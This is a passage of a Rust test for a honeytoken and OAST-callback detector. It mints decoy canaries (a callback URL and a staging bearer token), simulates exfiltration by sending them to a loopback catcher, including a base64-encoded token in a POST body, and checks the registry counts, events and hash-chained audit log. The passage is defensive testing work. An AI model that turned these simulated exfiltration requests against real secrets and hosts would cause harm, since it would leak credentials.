    let store = WorkspaceStore::open_in_memory()?;
    let bus = EventBus::new();
    let registry = Arc::new(HoneytokenRegistry::new());
    let audit = Arc::new(ProtectionAuditLog::new());

    let mut catcher = start_loopback_oast_catcher_with_honeytokens(
        "127.0.0.1:0",
        store.clone(),
        bus.clone(),
        Some(Arc::clone(&registry)),
        Some(Arc::clone(&audit)),
    )
    .await?;

    let base = format!("http://{}", catcher.listen_addr);
    let oast_canary = registry.mint_shared(
        "prod-rag-oast-canary",
        HoneytokenKind::OastCallbackUrl,
        "docs/internal-runbook.md",
        Some(&base),
    );
    let bearer_canary = registry.mint_shared(
        "staging-bearer-canary",
        HoneytokenKind::BearerToken,
        ".env.staging",
        None,
    );

    let oast_path = oast_canary
        .decoy_value
        .strip_prefix(&base)
        .ok_or("oast canary missing base prefix")?;
    let mut conn1 = tokio::net::TcpStream::connect(catcher.listen_addr).await?;
    let req1 = format!(
        "GET {oast_path}?exfil=1 HTTP/1.1\r\nHost: {}\r\nConnection: close\r\n\r\n",
        catcher.listen_addr
    );
    conn1.write_all(req1.as_bytes()).await?;
    let mut resp1 = Vec::new();
    conn1.read_to_end(&mut resp1).await?;
    assert!(String::from_utf8_lossy(&resp1).contains("200 OK"));

    let b64_bearer = base64_encode_test(bearer_canary.decoy_value.as_bytes(), true, false);
    let mut conn2 = tokio::net::TcpStream::connect(catcher.listen_addr).await?;
    let req2 = format!(
        "POST /cb/opaque HTTP/1.1\r\nHost: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{b64_bearer}",
        catcher.listen_addr,
        b64_bearer.len()
    );
    conn2.write_all(req2.as_bytes()).await?;
    let mut resp2 = Vec::new();
    conn2.read_to_end(&mut resp2).await?;
    assert!(String::from_utf8_lossy(&resp2).contains("200 OK"));

    let listed = registry.list();
    assert_eq!(listed.len(), 2);
    assert!(listed.iter().all(|r| r.trigger_count == 1));

    let callbacks = store.list_oast_callbacks(10)?;
    assert_eq!(callbacks.len(), 2);
    let labels: Vec<&str> = callbacks.iter().map(|c| c.label.as_str()).collect();
    assert!(labels.contains(&"prod-rag-oast-canary"));
    assert!(labels.contains(&"staging-bearer-canary"));

    let triggered_events: Vec<_> = bus
        .snapshot()
        .into_iter()
        .filter(|e| e.kind == EventKind::HoneytokenTriggered)
        .collect();
    assert_eq!(triggered_events.len(), 2);

    let audit_entries = audit.snapshot();
    assert_eq!(audit_entries.len(), 2);
    let tip = audit.tip_hash().ok_or("expected audit tip")?;
    assert!(verify_audit_entries_with_anchor(&audit_entries, Some(&tip)));

    catcher.shutdown();
    Ok(())
}
